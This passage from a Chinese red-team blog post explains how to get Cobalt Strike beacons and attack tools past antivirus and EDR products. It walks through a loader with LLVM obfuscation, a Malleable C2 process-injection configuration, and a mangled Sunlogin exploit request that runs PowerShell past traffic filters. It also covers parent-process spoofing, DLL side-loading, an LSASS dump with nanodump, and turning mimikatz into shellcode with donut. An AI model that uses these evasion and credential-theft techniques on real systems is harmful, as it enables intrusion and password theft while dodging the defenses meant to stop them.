使用过CS插件的师傅都知道，在这边加载一下CNA就好了，记得要重启客户端才能正确生效，否则是过不了卡巴的；下次面试官再问你如何过卡巴就用我这篇文章，如果面试官说不二开就过不了，就直接用我这篇文章打脸面试官（笑），实际上根本不需要而二开：

![](./images/36.webp)

不过，读者看过我之前的文章会发现有yara签名可以打标内存，但是红队无需担心，可以使用更加底层的LLVM混淆，每次编译都生成完全不同的特征，对源码打标变的毫无意义，请查看KomiMoe大佬的[工作](https://github.com/KomiMoe/Arkari)，我这里就不展开了，替换一下里面的编译器和编译参数就可以。

备注：可能LLVM混淆有bug或者致命错误会导致sleepmask加密失效甚至beacon崩溃，务必反复测试验证工作正常，如果只是为了逃逸卡巴斯基可以不混淆直接导入使用，但是商业EDR（Crowdstrike、bitdenfender这种顶级的）必须混淆，因为会集成内存yara规则重点打击。

### 上线测试

把这些技术组合在一起，一个不错的loader就起来了，起码应付99%杀毒和初级的分析人员没问题。

### 行为规避

当然上线完成还不够，我们上线完成之后如果要做各种敏感的操作，例如进程注入、内存执行.net程序、执行键盘监控、dump lsass内存、加入后门项持久化等，有行为检测的杀毒都会秒杀这种恶意操作，这个时候就需要我们针对这些进行特化规避，这些都是非常复杂深入的话题，我这里快速帮师傅过一下。

#### 进程注入

上线之后，CS默认的注入已经被查杀严重了，我们可以看一下配置文件用了什么类型的注入，我们CS配置文件写明了会执行下面4种注入

```js
 execute {

        # The order is important! Each step will be attempted (if applicable) until successful
        ## self-injection
        CreateThread "ntdll!RtlUserThreadStart+0x42";
        CreateThread;

        ## Injection via suspened processes (SetThreadContext|NtQueueApcThread-s)
        # OPSEC - when you use SetThreadContext; your thread will have a start address that reflects the original execution entry point of the temporary process.
        # SetThreadContext;
        NtQueueApcThread-s;

        ## Injection into existing processes
        # OPSEC Uses RWX stub - Detected by Get-InjectedThread. Less detected by some defensive products.
        #NtQueueApcThread;

        # CreateRemotThread - Vanilla cross process injection technique. Doesn't cross session boundaries
        # OPSEC - fires Sysmon Event 8
        CreateRemoteThread;

        # RtlCreateUserThread - Supports all architecture dependent corner cases (e.g., 32bit -> 64bit injection) AND injection across session boundaries
        # OPSEC - fires Sysmon Event 8. Uses Meterpreter implementation and RWX stub - Detected by Get-InjectedThread
        RtlCreateUserThread;
    }
```

完全理解这些注入原理不在本篇讨论范围，目前只需要知道所有技术的注入受限于底层的注入原理，并非所有的注入都能成功，而且杀毒查杀默认的严重，对付杀毒尽量不要使用原生的注入，目前Github上已经有很多开箱的高级注入可以使用，建议使用最近发布的[线程池注入](https://github.com/0xEr3bus/PoolPartyBof)；

虽然我们习惯性使用APC注入、DLL注入、线程池注入这种说法，但是深入研究其实可以分解为分配内存技术+写入技术+执行技术，Black Hat的演讲[Process Injection Techniques - Gotta Catch Them All](https://www.youtube.com/watch?v=xewv122qxnk),对于这几年的注入技术总结的非常全面，如果师傅深入理解背后的工作原理之后，开发出相关注入技术的变体还是很容易的。

### 流量层面的漏洞防御绕过

漏洞防御杀毒吹嘘的很牛逼，我们实际来看看，这是一个古老的向日葵漏洞，公开的POC发送，我们的payload被拦截了，不用说是正则匹配：

![](./images/37.webp)

绕过正则没啥难度，搞Web出身的师傅怎么可能还搞不定你的流量拦截，稍微fuzz变形就绕过了，杀毒不是WAF，没啥好说的，太弱了：

![](./images/38.webp)

```
GET /check?cmd=ping//////88ukjvyjufhilhl//..//../././././/..//../..%2Fwindows%2Fsystem32%2FWindowsPowerShell%2Fv1.0%2FpOweRshELl.exe+'echo%20vF2T7n' HTTP/1.1
Host: 192.168.43.171:49807
User-Agent: Mozilla/5.0 (Windows NT 6.1; gez-ER; rv:1.9.0.20) Gecko/6930-02-04 18:22:36 Firefox/3.6.19
Accept-Encoding: gzip, deflate, br
Accept: */*
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Cookie: CID=sobGzXzWBfSlSbdqnmkUbJMLEjhssRx1
```

执行命令也没问题，大部分杀毒本身就对这类流量混淆后的payload无能为力:

![](./images/39.webp)

360之前还能过的，现在杀进程链了，就过不了了。

### 进程行为、进程链的监控

假如explorer.exe出现网络连接会被杀软持续跟踪，直到销毁我们的beacon，但是如果注入到浏览器，浏览器发起存在网络连接是在正常不过的事情；如果要调用cmd.exe那么从explorer.exe调用再正常不过了，但是浏览器进程启动cmd.exe则是非常可疑的，这就是进程链监控的基本原理。

![](./images/40.webp)

为了绕过进程链的监控，通用的一般有两种方法，一种是进程注入到别的进程，另外一种是父进程欺骗；父进程欺骗这边我就不讲解原理了，先知已经有很多文章，我们直接用C2开箱即用的欺骗技术就好了，目前自带的技术生命力还是非常强的；如果上面两种都过不了，就得找WinCOM自行武器化，或者寻找入口进程本身的特性，这些都非常复杂，涉及知识面非常广泛，又是另外一个很大的话题了。

为了更好的解释，我本地搭建了tomcat模拟实战环境，可以看到，如果直接在冰蝎的命令执行，发现是无法执行敏感命令的，理由也很简单，java.exe这个进程本身就不太可能拉起cmd执行系统命令，会被杀软重点关注：

![](./images/41.webp)

可以看到执行一般的命令还好，但是敏感命令直接就寄了“Cannot run program “cmd.exe”: CreateProcess error=5, 拒绝访问。”意味着我们无法拉起这个进程：

![](./images/42.webp)

虚拟终端，常常用于被删除cmd环境的情况，它也没办法绕过进程链的检测：

![](./images/43.webp)

不过冰蝎有强大的反弹shell功能，可以一键打入各种C2的shellcode，上线各种后门，如果自己二改定义，这几乎绕过了所有杀软：

![](./images/44.webp)

你也许会好奇它的反弹shell是怎么实现绕过的，实际上就是利用强大灵活的java的jni实现载入c编写的dll上线，由于java本身是白签名程序，加上本身打入的方式只会java内部新启动一个线程，这种强大的灵活的规避性质足以绕过所有杀软和EDR，这部分就留到后门再填坑了，不得不再次感慨一下rebeyond大神出神入化的境界。

### DLL侧加载

DLL侧加载其实就是白+黑，对于更为严厉的杀软可以使用DLL侧加载，根据[“EDR Evasion Primer For Red Teamers”](https://www.youtube.com/watch?v=CKfjLnEMfvI)研究，即使是现在，绝大多数的EDR依然难以查杀此类躲藏在合法签名内执行的恶意程序，而且这招即使是APT组织也会使用，足够见其生命力之强，可以参考我之前写的文章增强这类实现部分，我也找两个个微软Windows defender的签名的EXE上传到Github上帮助大家练习：

![](./images/45.webp)

#### dump Lsass内存

dump lsass经过多年发展和对抗，已经派生出十几种攻击方法，深入理解牵扯出很多高级机制，非常难，好在我们也有武器化后的[工具](https://github.com/fortra/nanodump)可以直接拿来用；今年早些使用还可以用SSP加载的方法绕过所有EDR，但是现在被SOC Team的同事上报废了（搞的我文章得重新写，恼），现在就拿火绒演示一下了（笑）；

原始的mimikatz在火绒杀毒的情况下都dump不下来了，不过对付火绒只需要：

```
nanodump --fork --write C:\lsass.dmp
```

![](./images/46.png)

![](./images/47.webp)

卡巴斯基的lssas保护非常变态，请看今年的dump内存的测试[结果](https://www.av-comparatives.org/wp-content/uploads/2024/05/avc_LSASS_2024_Kaspersky.pdf),15种不同的高级dump技术都无法绕过它的保护，对于企业级的对抗得上驱动强度了，后面有机会再分享吧：

![](./images/48.webp)

### 通用工具的免杀方法

我们还想让注入技术发挥更强怎么办？有个魔法般的[工具](https://github.com/hasherezade/pe_to_shellcode)能吧所有PE文件转换为shellcode，只要注入技术ok，几乎立刻复活所有工具（0.0），只需要一行命令

```
pe2shc.exe <path to your PE> [output path*]
```

![](./images/49.webp)

当然还有其他转换shellcode的工具[donet](https://github.com/TheWover/donut),这个工具参数有点眼花缭乱，我这里给一条我最常用的:

```
donut.exe -i mimikatz.exe -o log.txt
```

![](./images/50.webp)

如果要想要shellcode小一些可以启用压缩算法，-z 1是默认的，目前可用的就1234，5还是有bug：

![](./images/51.webp)

需要注意，转换工具处理过的shellcode有查杀特征，我记得先知社区有师傅魔改过特征，非常适合持久运行的工具使用，之前记得有的，但是找了一下没找到，有师傅知道可以评论区留言；现在我们有很多方法可以获得任意EXE文件的shellcode，请别再烦恼静态免杀，专注动态对抗吧。

### 模拟真实环境测试

火绒6.0加入了内存查杀，我们也看看效果，[演示视频地址](https://github.com/kaliworld/easybypassdemo/blob/main/videos/output1.mp4)：

![](./images/52.webp)

卡巴斯基的演示截图，[演示视频地址](https://github.com/kaliworld/easybypassdemo/blob/main/videos/output2.mp4)：

![](./images/53.webp)

### 总结

本篇文章从Cobalt Strike的免杀切入，深入探讨了流量、内存、行为、沙箱等多种查杀角度的规避技术，虽然目前这些技术能规避绝大多数杀软，但是在顶尖对抗场景来说依然乏力，依然需要持续的学习和研究，欢迎师傅来我的[博客](https://blog.endlessparadox.com/)，希望这篇文章能让师傅玩得愉快！

![](./images/54.webp)

参考资料和工具：

<https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/malleable-c2_profile-language.htm>
<https://github.com/threatexpress/malleable-c2>
<https://www.youtube.com/watch?v=z8GIjk0rfbI&ab_channel=BsidesCymru>
<https://www.youtube.com/watch?v=-QRr_8pvOiY&ab_channel=DEFCONConference>
<https://github.com/fortra/nanodump/>
<https://en.wikipedia.org/wiki/Kernel_Patch_Protection>
<https://github.com/EgeBalci/sgn>
<https://github.com/hasherezade/pe_to_shellcode>
<https://anti-debug.checkpoint.com/>
<https://github.com/KomiMoe/Arkari>
<https://github.com/TheWover/donut>
<https://www.youtube.com/watch?v=CKfjLnEMfvI>
<https://klezvirus.github.io/RedTeaming/AV_Evasion/NoSysWhisper/>
<https://www.henry-blog.life/henry-blog/shellcode-jia-zai-qi/mo-kuai-cai-ta>
<https://0xdarkvortex.dev/hiding-in-plainsight/>
